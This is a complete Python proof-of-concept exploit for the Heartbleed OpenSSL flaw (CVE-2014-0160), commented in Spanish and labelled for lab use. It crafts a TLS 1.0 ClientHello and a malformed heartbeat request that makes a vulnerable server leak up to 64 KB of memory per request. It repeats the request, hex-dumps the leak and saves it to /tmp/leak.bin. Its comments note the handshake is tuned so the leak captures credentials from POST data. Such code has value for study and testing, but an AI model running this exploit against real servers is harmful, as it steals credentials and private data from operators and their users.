# Heartbleed (CVE-2014-0160) PoC
# Hace el handshake TLS y manda un HeartbeatRequest malformado.
# El servidor vulnerable responde con casi 64 KB de su propia memoria.
# El ClientHello imita al de metasploit (TLS 1.0, solo extension
# Heartbeat) para que la fuga caiga sobre los datos de las
# peticiones, no sobre otra zona del heap.

import argparse
import os
import re
import select
import socket
import struct
import sys
import time


def h2b(x):
    return bytes.fromhex(re.sub(r"\s", "", x))


# ClientHello identico al de metasploit: TLS 1.0, la lista clasica de cifrados y
# UNA sola extension (Heartbeat). Esto es lo que al final hace que la fuga pille
# las credenciales: con extensiones de mas (curvas, session_ticket) el server
# reserva memoria distinta y el latido lee otra zona del heap (no el POST).

# El ClientHello esta basado (casi calcado) en el de metasploit para TLS 1.0
# La variable CIPHERS es una colección de pares de 2 bytes que
# identifican una lista de combinaciṕon de intercambio de clave más
# cifrado más comprobación de integridad. Es la que usa metasploit.
# https://github.com/rapid7/metasploit-framework/blob/79f711367116cd10ed58f7b5d388cf3399044ebc/modules/auxiliary/scanner/ssl/openssl_heartbleed.rb#L4
# Ahi se puede mirar bien cuales son los tipos pero para simplificarlo
# no se ponen

CIPHERS = h2b("""
c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88 00 87
c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b
00 16 00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f
c0 1e 00 33 00 32 00 9a 00 99 00 45 00 44 c0 0e
c0 04 00 2f 00 96 00 41 c0 11 c0 07 c0 0c c0 02
00 05 00 04 00 15 00 12 00 09 00 14 00 11 00 08
00 06 00 03 00 ff
""")

# Esta función crea el paquete para poder hacer un ClientHellos


def build_hello():
    # Version TLS (1.0)
    body = b"\x03\x01"

    # Son 32 bytes random en los que 4 son de la hora.
    body += struct.pack(">I", int(time.time())) + os.urandom(28)

    # Longitud de session id 0
    body += b"\x00"

    # 2 bytes que dicen cuanto mide CIPHERS y el propio CIPHERS
    body += struct.pack(">H", len(CIPHERS)) + CIPHERS

    # Compresion: \x00 significa que no se comprime.
    body += b"\x01\x00"

    # Se declara que solo se usa la extension Heartbeat
    ext = b"\x00\x0f\x00\x01\x01"
    body += struct.pack(">H", len(ext)) + ext

    # Definicion de tipo de mensaje Handshake: ClientHello (\x01)
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body

    # record Handshake, TLS 1.0
    # Lo empaqueta en capa de registro TLS definiendolo como
    # \x16: registro tipo Handshake
    # \x03 01: versino de TLS (1.0)
    # La longitud del handshake y el propio handshake.
    return b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs


# Creacion del payloade de ClientHello
HELLO = build_hello()

# Este es el HeatbeatRequest malicioso y en lo que se basa el ataque.
HB = h2b("18 03 01 00 03 01 ff ff")


# Bytes
# \x18   : tipo de registro TLS (18 es el heartbleed)
# \x0301 : version = TLS 1.0
# \x0003 :  Longitud del mensaje que viene = 3 bytes
# Esos 3 bytes son el mensaje de Heartbeat
# \x01   : Tipo de mensaje dentro del Heartbeat, tipo 1 que es request.
# \xffff : longitud del payload del Heartbeat. Para el ataca esta puesto
#          al maximo 0xFFFF que son 65535 bytes.


# Lee los 'length' bytes que llegan desde el socket.
def recv_all(s, length, timeout=5):
    buf = b""
    while len(buf) < length:
        r, _, _ = select.select([s], [], [], timeout)
        if not r:
            return None
        chunk = s.recv(length - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


# Lee los registrso TLS
def recv_record(s, timeout=5):
    hdr = recv_all(s, 5, timeout)
    if hdr is None:
        return None, None, None
    typ, ver, ln = struct.unpack(">BHH", hdr)
    pay = recv_all(s, ln, timeout)
    return typ, ver, pay


# Explotación entera
# Primero manda el ClienteHello.
# Espera hasta el ServerHelloDone.
# Manda el Heartbeat malicioso.
# Guarda las respuestas que vienen particionadas de 16KB en 16KB hasta
# los mas o menos 64KB.
def leak_once(host, port):
    s = socket.socket()
    s.settimeout(4)
    s.connect((host, port))
    s.send(HELLO)
    while True:
        typ, ver, pay = recv_record(s)
        if typ is None:
            s.close()
            return None
        # Id del tipo de ServerHelloDone
        if typ == 22 and pay and pay[0] == 0x0E:
            break
    s.send(HB)
    data = bytearray()
    while True:
        typ, ver, pay = recv_record(s, timeout=2)
        # 24 = Heartbeat; 21 = Alert (parcheado); None = fin
        if typ != 24 or not pay:
            break
        data += pay
    s.close()
    return bytes(data) if data else None


def main():
    ap = argparse.ArgumentParser(description="Heartbleed PoC (lab)")
    ap.add_argument("host")
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("-n", "--loops", type=int, default=20, help="latidos a enviar")
    ap.add_argument(
        "--raw", action="store_true", help="volcar la memoria filtrada (hex+ascii)"
    )
    args = ap.parse_args()

    # El servidor s_server atiende solo una conexion a la vez;
    # mientras el cliente manda su trafico, algunos latidos se pierden.
    # Reintentamos con paciencia hasta juntar args.loops latidos buenos
    # (o agotar tiempo/intentos).
    import time

    dumped = bytearray()
    good = 0
    attempts = 0
    deadline = time.time() + 40
    while good < args.loops and attempts < args.loops * 5 and time.time() < deadline:
        attempts += 1
        try:
            pay = leak_once(args.host, args.port)
        except OSError:
            pay = None
        if pay:
            good += 1
            dumped += pay

    if good == 0:
        print(
            f"[-] {args.host}:{args.port} NO parece vulnerable (sin respuesta Heartbeat)."
        )
        sys.exit(1)

    print(
        f"[+] VULNERABLE a Heartbleed (CVE-2014-0160): {len(dumped)} bytes filtrados en {good} latidos ({attempts} intentos).\n"
    )

    if args.raw:
        for off in range(0, len(dumped), 16):
            chunk = dumped[off : off + 16]
            hexs = " ".join(f"{b:02x}" for b in chunk)
            text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
            print(f"  {off:05x}  {hexs:<47}  {text}")

    # escribir a fichero
    with open("/tmp/leak.bin", "wb") as f:
        f.write(dumped)


if __name__ == "__main__":
    main()
